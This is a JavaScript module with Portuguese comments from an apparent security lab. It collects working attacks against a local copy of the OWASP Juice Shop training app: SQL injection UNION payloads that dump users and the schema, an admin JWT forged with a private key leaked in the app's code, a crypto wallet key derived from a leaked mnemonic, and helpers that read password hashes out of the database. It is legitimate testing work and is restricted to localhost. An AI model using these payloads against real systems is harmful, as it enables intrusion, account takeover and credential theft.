// Ataques usados pelos testes (lab/testes/) e pela demonstração (lab/demo.mjs).
// Só rodam contra a NOSSA cópia local. Os segredos são lidos do código PÚBLICO da tag v20.5.0
// (clone em lab/sistema/juice-shop); nada é copiado para este repositório.
import { execFileSync } from 'node:child_process';
import { createECDH, createHmac, createSign, pbkdf2Sync } from 'node:crypto';
import { fileURLToPath } from 'node:url';

export function alvoLocal(url) {
  if (!/^http:\/\/(127\.0\.0\.1|localhost)(:\d+)?$/.test(url)) throw new Error(`Só testamos a nossa cópia local. Alvo recusado: ${url}`);
  return url;
}

const CLONE = fileURLToPath(new URL('./sistema/juice-shop', import.meta.url));
/** Arquivo como está publicado na versão examinada (não no clone local, que pode ter correções). */
export const codigoPublico = (arquivo) => execFileSync('git', ['-C', CLONE, 'show', `v20.5.0:${arquivo}`], { encoding: 'utf8' });

// ---------- HTTP ----------

export async function login(base, email, password) {
  const res = await fetch(`${base}/rest/user/login`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  return { status: res.status, body: await res.text() };
}

export async function buscar(base, q) {
  const res = await fetch(`${base}/rest/products/search?q=${encodeURIComponent(q)}`);
  return { status: res.status, body: await res.text() };
}

export async function listarUsuarios(base, token) {
  const res = await fetch(`${base}/api/Users`, { headers: { Authorization: `Bearer ${token}` } });
  return { status: res.status, body: await res.text() };
}

export async function abrirCarteira(base, privateKey) {
  const res = await fetch(`${base}/rest/web3/submitKey`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ privateKey }),
  });
  return { status: res.status, body: await res.text() };
}

export const UNION_USUARIOS = `qwert')) UNION SELECT id, email, password, ${Array.from({ length: 7 }, (_, i) => `'${i + 4}'`).join(', ')} FROM Users--`;
export const UNION_ESQUEMA = `qwert')) UNION SELECT sql, ${Array.from({ length: 9 }, (_, i) => `'${i + 2}'`).join(', ')} FROM sqlite_master--`;

// ---------- sessão forjada (JWT RS256 com a chave do código) ----------

const b64url = (x) => Buffer.from(typeof x === 'string' ? x : JSON.stringify(x)).toString('base64url');

export function chaveDeSessaoVazada() {
  const m = codigoPublico('lib/insecurity.ts').match(/const privateKey = '([^']+)'/);
  if (!m) throw new Error('não achei a chave no código publicado');
  return m[1].replace(/\\r/g, '\r').replace(/\\n/g, '\n');
}

export function tokenDeAdminForjado() {
  const agora = Math.floor(Date.now() / 1000);
  const payload = {
    status: 'success',
    data: { id: 1, email: 'admin@juice-sh.op', role: 'admin', deluxeToken: '', lastLoginIp: '', profileImage: '', totpSecret: '', isActive: true },
    iat: agora,
    exp: agora + 3600,
  };
  const corpo = `${b64url({ typ: 'JWT', alg: 'RS256' })}.${b64url(payload)}`;
  const assinatura = createSign('RSA-SHA256').update(corpo).sign(chaveDeSessaoVazada()).toString('base64url');
  return `${corpo}.${assinatura}`;
}

// ---------- carteira (BIP39 + BIP32, caminho padrão do Ethereum m/44'/60'/0'/0/0) ----------

const N = BigInt('0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141');
const hex32 = (n) => n.toString(16).padStart(64, '0');

export function chavePrivadaDaFrase(frase) {
  const seed = pbkdf2Sync(Buffer.from(frase.normalize('NFKD')), Buffer.from('mnemonic'), 2048, 64, 'sha512');
  let I = createHmac('sha512', 'Bitcoin seed').update(seed).digest();
  let k = BigInt('0x' + I.subarray(0, 32).toString('hex'));
  let c = I.subarray(32);
  for (const [i, endurecido] of [[44, true], [60, true], [0, true], [0, false], [0, false]]) {
    const idx = Buffer.alloc(4);
    idx.writeUInt32BE((endurecido ? 0x80000000 : 0) + i);
    let dados;
    if (endurecido) {
      dados = Buffer.concat([Buffer.alloc(1), Buffer.from(hex32(k), 'hex'), idx]);
    } else {
      const ecdh = createECDH('secp256k1');
      ecdh.setPrivateKey(Buffer.from(hex32(k), 'hex'));
      dados = Buffer.concat([ecdh.getPublicKey(null, 'compressed'), idx]);
    }
    I = createHmac('sha512', c).update(dados).digest();
    k = (BigInt('0x' + I.subarray(0, 32).toString('hex')) + k) % N;
    c = I.subarray(32);
  }
  return '0x' + hex32(k);
}

export function chaveDaCarteiraVazada() {
  const m = codigoPublico('routes/checkKeys.ts').match(/const mnemonic = '([^']+)'/);
  if (!m) throw new Error('não achei a frase no código publicado');
  return chavePrivadaDaFrase(m[1]);
}

// ---------- conta de teste com cartão (falha 04) ----------

/** Cria uma conta descartável, faz login e cadastra um cartão de teste. Só na nossa cópia local. */
export async function contaDeTesteComCartao(base) {
  const email = `lab-${Date.now()}-${Math.random().toString(36).slice(2, 8)}@mineirinhos.test`;
  const password = 'Senha-de-teste-1';
  const json = { 'content-type': 'application/json' };
  const cad = await fetch(`${base}/api/Users`, {
    method: 'POST',
    headers: json,
    body: JSON.stringify({ email, password, passwordRepeat: password, securityQuestion: { id: 1 }, securityAnswer: 'teste' }),
  });
  if (cad.status !== 201) throw new Error(`cadastro falhou: HTTP ${cad.status}`);
  const l = await login(base, email, password);
  const headers = { ...json, Authorization: `Bearer ${JSON.parse(l.body).authentication.token}` };
  const c = await fetch(`${base}/api/Cards`, {
    method: 'POST',
    headers,
    body: JSON.stringify({ fullName: 'Conta de Teste', cardNum: 4111111111111111, expMonth: 12, expYear: 2090 }),
  });
  const cartao = (await c.json()).data.id;
  const saldo = async () => (await (await fetch(`${base}/rest/wallet/balance`, { headers })).json()).data;
  const recarregar = async (balance) => {
    const r = await fetch(`${base}/rest/wallet/balance`, { method: 'PUT', headers, body: JSON.stringify({ balance, paymentId: cartao }) });
    return { status: r.status, body: await r.text() };
  };
  return { saldo, recarregar };
}

// ---------- contas de teste e banco da nossa cópia (falha 06) ----------

/** Cria uma conta descartável na nossa cópia e faz login. */
export async function contaDeTeste(base, password = 'Senha-de-teste-1') {
  const email = `lab-${Date.now()}-${Math.random().toString(36).slice(2, 8)}@mineirinhos.test`;
  const cad = await fetch(`${base}/api/Users`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ email, password, passwordRepeat: password, securityQuestion: { id: 1 }, securityAnswer: 'teste' }),
  });
  if (cad.status !== 201) throw new Error(`cadastro falhou: HTTP ${cad.status}`);
  const l = await login(base, email, password);
  const token = JSON.parse(l.body).authentication.token;
  return { email, password, token, headers: { 'content-type': 'application/json', Authorization: `Bearer ${token}` } };
}

/** Conteúdo (payload) de um token JWT. Não confere assinatura: é só para ver o que vai junto. */
export const conteudoDoToken = (token) => JSON.parse(Buffer.from(token.split('.')[1], 'base64url').toString());

/**
 * Lê a tabela de usuários direto do banco do contêiner (só a nossa cópia local).
 * Usa docker cp e o node:sqlite, sem dependências.
 */
export async function usuariosNoBanco(container) {
  const { mkdtempSync, rmSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { DatabaseSync } = await import('node:sqlite');
  const pasta = mkdtempSync(join(tmpdir(), 'juice-banco-'));
  try {
    const arquivo = join(pasta, 'juiceshop.sqlite');
    execFileSync('docker', ['cp', `${container}:/juice-shop/data/juiceshop.sqlite`, arquivo], { env: { ...process.env, MSYS_NO_PATHCONV: '1' } });
    const db = new DatabaseSync(arquivo, { readOnly: true });
    try {
      return db.prepare('SELECT email, password FROM Users').all();
    } finally {
      db.close();
    }
  } finally {
    rmSync(pasta, { recursive: true, force: true });
  }
}
